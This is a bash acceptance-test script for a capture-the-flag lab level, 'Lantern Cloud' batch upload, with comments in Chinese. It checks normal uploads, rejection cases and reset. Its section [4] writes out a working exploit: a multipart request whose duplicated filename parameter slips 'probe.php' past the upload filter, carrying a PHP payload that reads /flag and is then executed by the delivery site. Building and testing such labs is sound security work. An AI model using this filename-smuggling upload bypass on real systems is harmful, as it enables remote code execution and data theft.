#!/usr/bin/env bash
# 第 12 关验收：正常批次 / 预期链（重复 filename 首末取值分歧）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8112
export LAB_EDGE_PORT="${LAB_EDGE_PORT:-19112}"
EDGE="http://127.0.0.1:${LAB_EDGE_PORT}"

echo "== 第 12 关 · Lantern Cloud 批量上传 =="
lab_down; lab_up; lab_wait /healthz

wait_edge_status() {
  local url="$1" code='000'
  for _ in $(seq 1 40); do
    code=$(curl -sS -o /dev/null -w '%{http_code}' --max-time 2 "$url" 2>/dev/null || true)
    [ "$code" = "200" ] && break
    sleep 0.3
  done
  printf '%s' "$code"
}
wait_edge_file() {
  local url="$1" out=''
  for _ in $(seq 1 40); do
    out=$(curl -sS --max-time 2 "$url" 2>/dev/null || true)
    case "$out" in *"$2"*) printf '%s' "$out"; return 0 ;; esac
    sleep 0.3
  done
  printf '%s' "$out"
}
json_batch() { python3 -c "import json,sys;print(json.load(open(sys.argv[1])).get('batch',''))" "$1"; }

printf '\n[1] 正常业务\n'
page=$(curl -sS "$BASE/batch")
assert_contains "$page" "批量上传" "上传页显示业务名称"
assert_contains "$page" "PHP 8.3" "上传页显示站点运行时"
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAusB9Y9Zl1sAAAAASUVORK5CYII=' | base64 -d > "$TMP/photo.png"
printf '交付说明\n' > "$TMP/notes.txt"
code=$(curl -sS -o "$TMP/b1.json" -w '%{http_code}' \
  -F "files=@$TMP/photo.png;type=image/png;filename=photo.png" \
  -F "files=@$TMP/notes.txt;type=text/plain;filename=notes.txt" \
  "$BASE/api/batch" || true)
assert_eq "$code" "200" "合法批次提交成功"
assert_contains "$(cat "$TMP/b1.json")" '"name":"photo.png"' "结果含第一个文件名"
assert_contains "$(cat "$TMP/b1.json")" '"name":"notes.txt"' "结果含第二个文件名"
b1=$(json_batch "$TMP/b1.json")
assert_eq "$b1" "b-1" "批次按顺序编号"
page=$(curl -sS "$BASE/deployments/$b1")
assert_contains "$page" "photo.png" "批次详情显示图片"
assert_contains "$page" "notes.txt" "批次详情显示文档"
assert_contains "$page" "$EDGE/$b1/photo.png" "批次详情给出公开地址"
assert_eq "$(wait_edge_status "$EDGE/$b1/photo.png")" "200" "交付站点提供图片"
assert_eq "$(curl -sS "$EDGE/$b1/notes.txt")" "交付说明" "交付站点内容与原始文件一致"
code=$(curl -sS -o "$TMP/b2.json" -w '%{http_code}' \
  -F "files=@$TMP/notes.txt;type=text/plain;filename=only.txt" "$BASE/api/batch" || true)
assert_eq "$code" "200" "第二批提交成功"
b2=$(json_batch "$TMP/b2.json")
assert_eq "$b2" "b-2" "第二批使用独立编号"
assert_not_contains "$(curl -sS "$BASE/deployments/$b2")" "photo.png" "批次之间相互隔离"

printf '\n[2] 反例\n'
printf '<?php echo 1; ?>\n' > "$TMP/probe.php"
code=$(curl -sS -o "$TMP/deny.json" -w '%{http_code}' \
  -F "files=@$TMP/probe.php;type=application/octet-stream;filename=probe.php" \
  "$BASE/api/batch" || true)
assert_eq "$code" "403" "可执行扩展名被拒绝"
assert_contains "$(cat "$TMP/deny.json")" "文件类型不在允许范围内" "拒绝文案为业务提示"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/deployments/b-3")" "404" "被拒绝的批次没有创建"
python3 - "$TMP/dup-first.bin" <<'PY'
import sys
b = '----lantern12a'
body = (
    f'--{b}\r\nContent-Disposition: form-data; name="files"; filename="probe.php"; filename="cover.jpg"\r\n'
    f'Content-Type: application/octet-stream\r\n\r\n<?php echo 1; ?>\r\n'
    f'--{b}--\r\n'
).encode()
open(sys.argv[1], 'wb').write(body)
PY
code=$(curl -sS -o /dev/null -w '%{http_code}' -H 'Content-Type: multipart/form-data; boundary=----lantern12a' \
  --data-binary "@$TMP/dup-first.bin" "$BASE/api/batch" || true)
assert_eq "$code" "403" "首个文件名为可执行类型时被拒绝"

printf '\n[3] 无剧透（预期链之前）\n'
lab_spoiler / /batch "/deployments/$b1"

printf '\n[4] 预期链：重复 filename 首末取值分歧 → 发布目录执行\n'
python3 - "$TMP/dup-last.bin" <<'PY'
import sys
b = '----lantern12b'
payload = "<?php echo file_get_contents('/flag'); ?>"
body = (
    f'--{b}\r\nContent-Disposition: form-data; name="files"; filename="cover.jpg"; filename="probe.php"\r\n'
    f'Content-Type: image/jpeg\r\n\r\n{payload}\r\n'
    f'--{b}--\r\n'
).encode()
open(sys.argv[1], 'wb').write(body)
PY
code=$(curl -sS -o "$TMP/b3.json" -w '%{http_code}' \
  -H 'Content-Type: multipart/form-data; boundary=----lantern12b' \
  --data-binary "@$TMP/dup-last.bin" "$BASE/api/batch" || true)
assert_eq "$code" "200" "重复文件名请求被面板接受"
assert_contains "$(cat "$TMP/b3.json")" '"name":"probe.php"' "入库名按末个 filename 落盘"
b3=$(json_batch "$TMP/b3.json")
assert_eq "$b3" "b-3" "预期链批次占一个编号"
page=$(curl -sS "$BASE/deployments/$b3")
assert_contains "$page" "probe.php" "批次详情显示实际落盘名"
logs=$("${COMPOSE[@]}" logs lantern-12-app 2>/dev/null || true)
assert_contains "$logs" "[panel] busboy field=files filename=cover.jpg" "面板日志记录首个文件名"
assert_contains "$logs" "[ingest] hapi filename=probe.php" "入库日志记录末个文件名"
out=$(wait_edge_file "$EDGE/$b3/probe.php" "$FLAG")
assert_contains "$out" "$FLAG" "交付站点执行脚本并输出目标内容"

printf '\n[5] 重置\n'
lab_reset; lab_wait /healthz
assert_contains "$(curl -sS "$BASE/batch")" "还没有批次" "重置后批次归零"
code=$(curl -sS -o "$TMP/r1.json" -w '%{http_code}' \
  -F "files=@$TMP/photo.png;type=image/png;filename=again.png" "$BASE/api/batch" || true)
assert_eq "$code" "200" "重置后正常批次仍然成立"
assert_eq "$(json_batch "$TMP/r1.json")" "b-1" "重置后批次重新编号"

lab_finish
